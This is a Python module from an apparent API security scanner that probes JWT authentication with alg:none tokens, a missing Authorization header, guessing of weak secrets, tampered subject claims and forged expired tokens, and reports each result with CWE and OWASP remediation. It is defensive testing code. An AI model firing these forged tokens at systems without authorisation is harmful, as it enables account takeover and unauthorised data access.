"""JWT authentication attacks."""

from __future__ import annotations

from datetime import datetime, timedelta, timezone
from typing import List

from jose import jwt

from src.phase1.models.request import AuthType, IDORequest
from src.phase2.executor.http_executor import HttpExecutor
from src.phase2.models.test_result import Severity, TestStatus
from src.phase2.scanner.common import (
    COMMON_JWT_SECRETS,
    guess_jwt_secret,
    make_test_result,
    request_without_auth,
    unsigned_jwt_from_payload,
    serialize_request,
)


async def run(request: IDORequest, executor: HttpExecutor, baseline, max_concurrency: int = 5):
    if not request.auth or request.auth.type != AuthType.BEARER_JWT or not request.auth.token:
        return []

    token = request.auth.token
    findings = []
    findings.append(await _jwt_alg_none(request, executor, baseline))
    findings.append(await _jwt_missing_auth(request, executor, baseline))
    findings.append(await _jwt_weak_secret(request, baseline))
    findings.append(await _jwt_subject_tamper(request, executor, baseline, token))
    findings.append(await _jwt_expired(request, executor, baseline, token))
    return [finding for finding in findings if finding is not None]


async def _jwt_alg_none(request: IDORequest, executor: HttpExecutor, baseline):
    token = request.auth.token if request.auth and request.auth.token else request.headers.get("Authorization", "")
    token = token.replace("Bearer ", "")
    parts = token.split(".")
    if len(parts) < 2:
        return None
    header = jwt.get_unverified_header(token)
    for variant in ["none", "None", "NONE", "nOnE"]:
        header["alg"] = variant
        unsigned_token = unsigned_jwt_from_payload(jwt.get_unverified_claims(token), header={"alg": variant, "typ": header.get("typ", "JWT")})
        candidate = request.model_copy(deep=True)
        candidate.headers = dict(candidate.headers)
        candidate.headers["Authorization"] = f"Bearer {unsigned_token}"
        candidate.auth.token = unsigned_token
        result = await executor.execute(candidate)
        if 200 <= result.status_code < 300:
            return make_test_result(
                test_id="jwt_alg_none_001",
                test_name="JWT Algorithm None Attack",
                category="authentication",
                sub_category="jwt",
                severity=Severity.CRITICAL,
                status=TestStatus.VULNERABLE,
                request=request,
                evidence="API accepted unsigned JWT with alg:none",
                remediation="Reject alg:none and enforce a strict algorithm whitelist.",
                cwe_id="CWE-347",
                owasp_ref="API2:2023",
                modified_request=candidate.model_dump(mode="json"),
                test_response=result.model_dump(mode="json"),
                original_response=baseline.model_dump(mode="json"),
            )
    return make_test_result(
        test_id="jwt_alg_none_001",
        test_name="JWT Algorithm None Attack",
        category="authentication",
        sub_category="jwt",
        severity=Severity.CRITICAL,
        status=TestStatus.SAFE,
        request=request,
        evidence="Unsigned JWT was rejected",
        remediation="Reject alg:none and enforce a strict algorithm whitelist.",
        cwe_id="CWE-347",
        owasp_ref="API2:2023",
        original_response=baseline.model_dump(mode="json"),
    )


async def _jwt_missing_auth(request: IDORequest, executor: HttpExecutor, baseline):
    candidate = request_without_auth(request)
    result = await executor.execute(candidate)
    vulnerable = 200 <= result.status_code < 300
    return make_test_result(
        test_id="jwt_missing_auth_007",
        test_name="JWT Missing Auth Header",
        category="authentication",
        sub_category="jwt",
        severity=Severity.CRITICAL,
        status=TestStatus.VULNERABLE if vulnerable else TestStatus.SAFE,
        request=request,
        evidence="Endpoint responds 200 OK with no Authorization header" if vulnerable else "Missing Authorization header was rejected",
        remediation="Require Authorization on every protected endpoint.",
        cwe_id="CWE-287",
        owasp_ref="API2:2023",
        modified_request=candidate.model_dump(mode="json"),
        test_response=result.model_dump(mode="json"),
        original_response=baseline.model_dump(mode="json"),
    )


async def _jwt_weak_secret(request: IDORequest, baseline):
    token = request.auth.token if request.auth else None
    if not token:
        return None
    secret = guess_jwt_secret(token)
    if not secret:
        return make_test_result(
            test_id="jwt_weak_secret_002",
            test_name="JWT Weak Secret Brute Force",
            category="authentication",
            sub_category="jwt",
            severity=Severity.INFO,
            status=TestStatus.SAFE,
            request=request,
            evidence="JWT secret was not cracked with common secrets",
            remediation="Use a high-entropy secret or asymmetric signing.",
            cwe_id="CWE-521",
            owasp_ref="API2:2023",
            original_response=baseline.model_dump(mode="json"),
        )
    return make_test_result(
        test_id="jwt_weak_secret_002",
        test_name="JWT Weak Secret Brute Force",
        category="authentication",
        sub_category="jwt",
        severity=Severity.CRITICAL,
        status=TestStatus.VULNERABLE,
        request=request,
        evidence=f"JWT secret cracked: '{secret}' — all tokens can be forged",
        remediation="Replace weak symmetric keys with a strong secret or asymmetric JWT signing.",
        cwe_id="CWE-521",
        owasp_ref="API2:2023",
        original_response=baseline.model_dump(mode="json"),
    )


async def _jwt_subject_tamper(request: IDORequest, executor: HttpExecutor, baseline, token: str):
    try:
        header = jwt.get_unverified_header(token)
        payload = jwt.get_unverified_claims(token)
    except Exception:
        return None

    keys = [key for key in ["sub", "user_id", "userId", "uid", "id", "user"] if key in payload]
    if not keys:
        return None

    key = keys[0]
    candidates = ["1", "2", "admin", "0", "null", "-1"]
    if isinstance(payload.get(key), int):
        candidates.extend([str(payload[key] - 1), str(payload[key] + 1)])

    for value in candidates:
        new_payload = dict(payload)
        new_payload[key] = value if not isinstance(payload.get(key), int) else int(value) if value.lstrip("-").isdigit() else value
        forged = unsigned_jwt_from_payload(new_payload)
        candidate = request.model_copy(deep=True)
        candidate.headers = dict(candidate.headers)
        candidate.headers["Authorization"] = f"Bearer {forged}"
        candidate.auth.token = forged
        result = await executor.execute(candidate)
        if 200 <= result.status_code < 300 and result.response_body != baseline.response_body:
            return make_test_result(
                test_id="jwt_subject_tamper_004",
                test_name="JWT Subject Claim Tampering",
                category="authentication",
                sub_category="jwt",
                severity=Severity.HIGH,
                status=TestStatus.VULNERABLE,
                request=request,
                evidence="API accepted modified subject claim — potential IDOR via JWT",
                remediation="Validate JWT subject against the authenticated principal and object ownership.",
                cwe_id="CWE-639",
                owasp_ref="API1:2023",
                modified_request=candidate.model_dump(mode="json"),
                test_response=result.model_dump(mode="json"),
                original_response=baseline.model_dump(mode="json"),
            )

    return make_test_result(
        test_id="jwt_subject_tamper_004",
        test_name="JWT Subject Claim Tampering",
        category="authentication",
        sub_category="jwt",
        severity=Severity.HIGH,
        status=TestStatus.SAFE,
        request=request,
        evidence="Subject claim tampering was rejected or had no effect",
        remediation="Validate JWT subject against the authenticated principal and object ownership.",
        cwe_id="CWE-639",
        owasp_ref="API1:2023",
        original_response=baseline.model_dump(mode="json"),
    )


async def _jwt_expired(request: IDORequest, executor: HttpExecutor, baseline, token: str):
    try:
        payload = jwt.get_unverified_claims(token)
    except Exception:
        return None
    if "exp" not in payload:
        return None

    payload = dict(payload)
    payload["exp"] = int((datetime.now(timezone.utc) - timedelta(days=1)).timestamp())
    forged = unsigned_jwt_from_payload(payload)
    candidate = request.model_copy(deep=True)
    candidate.headers = dict(candidate.headers)
    candidate.headers["Authorization"] = f"Bearer {forged}"
    candidate.auth.token = forged
    result = await executor.execute(candidate)
    vulnerable = 200 <= result.status_code < 300
    return make_test_result(
        test_id="jwt_expired_005",
        test_name="Expired Token Reuse",
        category="authentication",
        sub_category="jwt",
        severity=Severity.HIGH,
        status=TestStatus.VULNERABLE if vulnerable else TestStatus.SAFE,
        request=request,
        evidence="API accepted JWT with expired exp claim" if vulnerable else "Expired JWT was rejected",
        remediation="Reject expired tokens and enforce clock-skew aware expiry validation.",
        cwe_id="CWE-613",
        owasp_ref="API2:2023",
        modified_request=candidate.model_dump(mode="json"),
        test_response=result.model_dump(mode="json"),
        original_response=baseline.model_dump(mode="json"),
    )
